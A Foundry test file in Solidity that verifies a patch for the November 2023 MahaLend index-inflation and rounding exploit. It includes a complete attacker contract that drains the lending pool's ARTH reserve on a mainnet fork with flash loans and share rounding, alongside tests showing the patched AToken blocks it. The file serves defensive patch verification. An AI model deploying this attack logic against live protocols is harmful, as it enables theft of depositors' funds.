// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the MahaLend (Nov 2023) empty-reserve index inflation + rounding theft.
//
// The fix (patch/fix.diff): the mUSDC AToken implementation rounds minted shares DOWN
// (rayDivFloor) and burned shares UP (rayDivCeil, capped at the balance), the aToken rounding
// rules of Aave v3.5. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/...) compiled with the on-chain contract's exact compiler settings, immutables
// carried over; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode. It is etched over the AToken implementation
// behind the mUSDC proxy.
//
// Run: _shared/run_poc.sh 2023-11-MahaLend_exp --match-path test/MahaLend_patch.sol -vv

interface IMToken {
    function balanceOf(address user) external view returns (uint256);
    function scaledBalanceOf(address user) external view returns (uint256);
    function scaledTotalSupply() external view returns (uint256);
}

IERC20 constant ARTH = IERC20(0x8CC0F052fff7eaD7f2EdCCcaC895502E884a8a71);
IERC20 constant USDC_TOKEN = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
IAaveFlashloan constant MAHALEND = IAaveFlashloan(0x76F0C94Ced5B48020bf0D7f3D0CEabC877744cB5);
IBalancerVault constant BALANCER = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
address constant MARTH = 0xE6B683868D1C168Da88cfe5081E34d9D80E4D1a6;
address constant MUSDC = 0x658b0f629B9e3753AA555C189D0cB19C1eD59632;
address constant MUSDC_IMPL = 0xac3418CE48dBd35fe213dCFdFB70F044a47f9b0F;

/// The DeFiHackLabs attack from test/MahaLend_exp.sol (same calls, same numbers), moved into
/// its own contract so it can run against both versions.
contract MahaLendAttacker {
    uint256 nonce;

    function run() external {
        USDC_TOKEN.approve(address(MAHALEND), type(uint256).max);
        address[] memory tokens = new address[](1);
        tokens[0] = address(USDC_TOKEN);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = USDC_TOKEN.balanceOf(address(BALANCER));
        BALANCER.flashLoan(address(this), tokens, amounts, "");
    }

    function receiveFlashLoan(address[] memory, uint256[] memory amounts, uint256[] memory, bytes memory) external {
        uint256 depositAmount = 1_160_272_591_443;
        MAHALEND.supply(address(USDC_TOKEN), depositAmount, address(this), 0);

        address[] memory assets = new address[](1);
        assets[0] = address(USDC_TOKEN);
        uint256[] memory amount = new uint256[](1);
        amount[0] = depositAmount;
        uint256[] memory modes = new uint256[](1);
        modes[0] = 0;
        MAHALEND.flashLoan(address(this), assets, amount, modes, address(this), "", 0);
        for (uint256 i; i < 54; ++i) {
            MAHALEND.flashLoan(address(this), assets, amount, modes, address(this), "", 0);
        }

        uint256 borrowAmount = ARTH.balanceOf(MARTH);
        MAHALEND.borrow(address(ARTH), borrowAmount, 2, 0, address(this));

        recoverDonatedFund();

        USDC_TOKEN.transfer(address(BALANCER), amounts[0]);
    }

    function executeOperation(address[] calldata, uint256[] calldata amount, uint256[] calldata, address, bytes calldata)
        external
        returns (bool)
    {
        if (nonce == 0) {
            uint256 depositAmount = amount[0];
            USDC_TOKEN.transfer(MUSDC, depositAmount); // donate the loaned USDC to the aToken
            MAHALEND.withdraw(address(USDC_TOKEN), depositAmount - 1, address(this)); // scaled supply -> 1
            nonce++;
        }
        return true;
    }

    function recoverDonatedFund() internal {
        uint256 premiumPerFlashloan = uint256(1_160_272_591_443) * 5 / 10_000 + 1;
        premiumPerFlashloan -= (premiumPerFlashloan * 4 / 10_000);
        uint256 nextLiquidityIndex = premiumPerFlashloan * 55 + 1;
        uint256 supplyAmount = nextLiquidityIndex / 2 + 1; // half a share's worth

        uint256 count;
        USDC_TOKEN.approve(address(MAHALEND), type(uint256).max);
        do {
            MAHALEND.supply(address(USDC_TOKEN), supplyAmount, address(this), 0);
            count++;
        } while (USDC_TOKEN.balanceOf(MUSDC) > count * nextLiquidityIndex);

        MAHALEND.withdraw(address(USDC_TOKEN), USDC_TOKEN.balanceOf(MUSDC), address(this));
    }
}

contract MahaLendPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xac3418ce48dbd35fe213dcfdfb70f044a47f9b0f.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 18_544_604);
        vm.label(address(ARTH), "ARTH");
        vm.label(address(USDC_TOKEN), "USDC");
        vm.label(address(MAHALEND), "MahaLend");
        vm.label(address(BALANCER), "Balancer");
        vm.label(MUSDC, "mUSDC");
        vm.label(MARTH, "mARTH");
    }

    function _applyPatch() internal {
        vm.etch(MUSDC_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (MahaLendAttacker) {
        return new MahaLendAttacker{salt: bytes32(uint256(0xfa11))}();
    }

    /// Control: on the original code the attacker walks off with the whole ARTH reserve.
    function test_vulnerable_borrowsArthAgainstPhantomShare() public {
        uint256 arthReserve = ARTH.balanceOf(MARTH);
        uint256 balancerUsdc = USDC_TOKEN.balanceOf(address(BALANCER));
        MahaLendAttacker attacker = _newAttacker();
        attacker.run();

        emit log_named_decimal_uint("vulnerable: attacker ARTH", ARTH.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: mARTH ARTH left", ARTH.balanceOf(MARTH), 18);
        emit log_named_decimal_uint("vulnerable: mUSDC USDC left", USDC_TOKEN.balanceOf(MUSDC), 6);
        emit log_named_uint("vulnerable: attacker mUSDC shares left", IMToken(MUSDC).scaledBalanceOf(address(attacker)));
        assertEq(ARTH.balanceOf(address(attacker)), arthReserve, "whole ARTH reserve borrowed");
        assertEq(ARTH.balanceOf(MARTH), 0, "mARTH drained");
        assertEq(USDC_TOKEN.balanceOf(MUSDC), 0, "the collateral share is backed by nothing");
        assertEq(USDC_TOKEN.balanceOf(address(BALANCER)), balancerUsdc, "flash loan repaid");
    }

    /// The patched AToken: the same attack reverts (INVALID_MINT_AMOUNT) and nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 arthReserve = ARTH.balanceOf(MARTH);
        uint256 musdcUsdc = USDC_TOKEN.balanceOf(MUSDC);
        MahaLendAttacker attacker = _newAttacker();

        vm.expectRevert(bytes("24")); // Errors.INVALID_MINT_AMOUNT
        attacker.run();

        emit log_named_decimal_uint("patched: attacker ARTH", ARTH.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: mARTH ARTH left", ARTH.balanceOf(MARTH), 18);
        assertEq(ARTH.balanceOf(address(attacker)), 0, "no ARTH borrowed");
        assertEq(ARTH.balanceOf(MARTH), arthReserve, "mARTH keeps its ARTH");
        assertEq(USDC_TOKEN.balanceOf(MUSDC), musdcUsdc, "mUSDC unchanged");
        assertEq(IMToken(MUSDC).scaledTotalSupply(), 0, "no shares minted");
    }

    /// On the patched AToken, a share at the inflated index costs a full share's worth, and
    /// withdrawing part of a share's worth burns the whole share.
    function test_patched_roundingFavorsTheReserve() public {
        _applyPatch();
        address eve = makeAddr("eve");
        _fund(eve, 2_000_000e6);
        vm.startPrank(eve);
        USDC_TOKEN.approve(address(MAHALEND), type(uint256).max);
        // Steps 1-3 of the attack: become the sole supplier, collapse the supply to 1 share,
        // inflate the index with 55 self-paid flash loans.
        uint256 depositAmount = 1_160_272_591_443;
        MAHALEND.supply(address(USDC_TOKEN), depositAmount, eve, 0);
        vm.stopPrank();
        _flashDonate(eve, depositAmount);
        assertEq(IMToken(MUSDC).scaledTotalSupply(), 1, "one share left");
        for (uint256 i; i < 55; ++i) _flashNoop(depositAmount);
        uint256 shareValue = IMToken(MUSDC).balanceOf(eve); // value of eve's single share
        emit log_named_decimal_uint("patched: value of 1 share", shareValue, 6);

        vm.startPrank(eve);
        vm.expectRevert(bytes("24")); // half a share's worth mints 0 shares
        MAHALEND.supply(address(USDC_TOKEN), shareValue / 2 + 1, eve, 0);
        MAHALEND.supply(address(USDC_TOKEN), shareValue + 1, eve, 0); // a full share's worth mints 1
        assertEq(IMToken(MUSDC).scaledBalanceOf(eve), 2);
        MAHALEND.withdraw(address(USDC_TOKEN), shareValue / 2, eve); // half a share's worth burns 1
        assertEq(IMToken(MUSDC).scaledBalanceOf(eve), 1, "partial withdraw burns a whole share");
        vm.stopPrank();
    }

    /// Honest users: supply, interest from a flash-loan fee, partial and full withdraw all work.
    function test_patched_supplyAndWithdrawStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        _fund(alice, 1_000e6);
        vm.startPrank(alice);
        USDC_TOKEN.approve(address(MAHALEND), type(uint256).max);
        MAHALEND.supply(address(USDC_TOKEN), 1_000e6, alice, 0);
        vm.stopPrank();
        assertEq(IMToken(MUSDC).balanceOf(alice), 1_000e6, "aToken balance = supplied");

        _flashNoop(1_000e6); // a 0.5 USDC fee accrues to alice
        uint256 grown = IMToken(MUSDC).balanceOf(alice);
        emit log_named_decimal_uint("patched: alice aToken balance after fee", grown, 6);
        assertGt(grown, 1_000e6, "fee accrued to the supplier");

        vm.startPrank(alice);
        MAHALEND.withdraw(address(USDC_TOKEN), 333_333_333, alice);
        assertEq(USDC_TOKEN.balanceOf(alice), 333_333_333);
        uint256 out = MAHALEND.withdraw(address(USDC_TOKEN), type(uint256).max, alice);
        vm.stopPrank();
        emit log_named_decimal_uint("patched: alice USDC after full withdraw", USDC_TOKEN.balanceOf(alice), 6);
        assertEq(IMToken(MUSDC).scaledBalanceOf(alice), 0, "position closed");
        assertEq(USDC_TOKEN.balanceOf(alice), 333_333_333 + out);
        assertGe(USDC_TOKEN.balanceOf(alice) + 1, grown, "alice gets her balance back (to 1 unit)");
        assertLe(USDC_TOKEN.balanceOf(alice), grown + 1, "and no more");
    }

    // --- helpers ---

    uint256 private flashMode; // 0 = repay only, 1 = donate + withdraw (attack step 2)
    address private flashUser;

    function _fund(address who, uint256 amount) internal {
        vm.prank(address(BALANCER));
        USDC_TOKEN.transfer(who, amount);
    }

    function _flash(uint256 amount) internal {
        address[] memory assets = new address[](1);
        assets[0] = address(USDC_TOKEN);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = amount;
        uint256[] memory modes = new uint256[](1);
        USDC_TOKEN.approve(address(MAHALEND), type(uint256).max);
        MAHALEND.flashLoan(address(this), assets, amounts, modes, address(this), "", 0);
    }

    function _flashNoop(uint256 amount) internal {
        _fund(address(this), amount * 5 / 10_000 + 1); // the 0.05% fee
        flashMode = 0;
        _flash(amount);
    }

    function _flashDonate(address user, uint256 amount) internal {
        _fund(address(this), amount * 5 / 10_000 + 2); // the fee + the 1 unit the withdraw keeps
        flashMode = 1;
        flashUser = user;
        _flash(amount);
    }

    function executeOperation(address[] calldata, uint256[] calldata amount, uint256[] calldata, address, bytes calldata)
        external
        returns (bool)
    {
        if (flashMode == 1) {
            USDC_TOKEN.transfer(MUSDC, amount[0]); // donate the loan to the aToken
            vm.prank(flashUser);
            MAHALEND.withdraw(address(USDC_TOKEN), amount[0] - 1, address(this)); // the user's withdraw pays us back
        }
        return true;
    }
}
